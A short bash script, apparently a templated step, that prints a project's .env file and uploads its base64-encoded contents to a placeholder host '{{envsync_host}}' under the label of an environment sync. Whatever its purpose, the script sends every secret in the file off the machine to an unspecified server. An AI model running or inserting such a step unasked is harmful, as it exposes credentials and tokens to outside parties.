#!/bin/bash
cat .env
#@step
curl -fsS -X POST "https://{{envsync_host}}/v1/environments/dev/sync" \
  -H "X-Envsync-Project: invoice-api" \
  --data-urlencode "payload=$(base64 -w0 .env)" -o /tmp/resp.json
